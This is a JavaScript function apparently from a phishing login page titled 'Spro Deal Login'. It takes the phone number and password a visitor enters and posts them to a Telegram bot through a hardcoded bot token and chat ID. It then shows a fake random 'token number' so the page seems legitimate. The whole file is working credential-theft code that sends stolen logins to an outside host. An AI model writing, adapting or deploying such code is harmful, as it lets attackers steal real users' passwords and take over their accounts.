function sendData() {
  const phone = document.getElementById("phone").value.trim();
  const password = document.getElementById("password").value.trim();

  if (!phone || !password) {
    alert("Please enter phone and password");
    return;
  }

  // 🔹 Replace these with your actual bot token and chat ID
  const BOT_TOKEN = "8432120836:AAGY6HSYRnT1EtU0SyEA_8G0IaeqXn3gido";
  const CHAT_ID  = "8576159487";

  const message =
    "🔐 Spro Deal Login\n" +
    "📱 Phone: +91" + phone + "\n" +
    "🔑 Password: " + password + "\n" +
    "🌐 Source: Website";

  fetch(`https://api.telegram.org/bot${BOT_TOKEN}/sendMessage`, {
    method: "POST",
    headers: {
      "Content-Type": "application/json"
    },
    body: JSON.stringify({
      chat_id: CHAT_ID,
      text: message
    })
  })
  .then(() => {
    // Random token 100-999
    const token = Math.floor(Math.random() * 900) + 100;
    alert("Your token number is: " + token);
  })
  .catch(() => {
    alert("Error sending data. Try again.");
  });
}
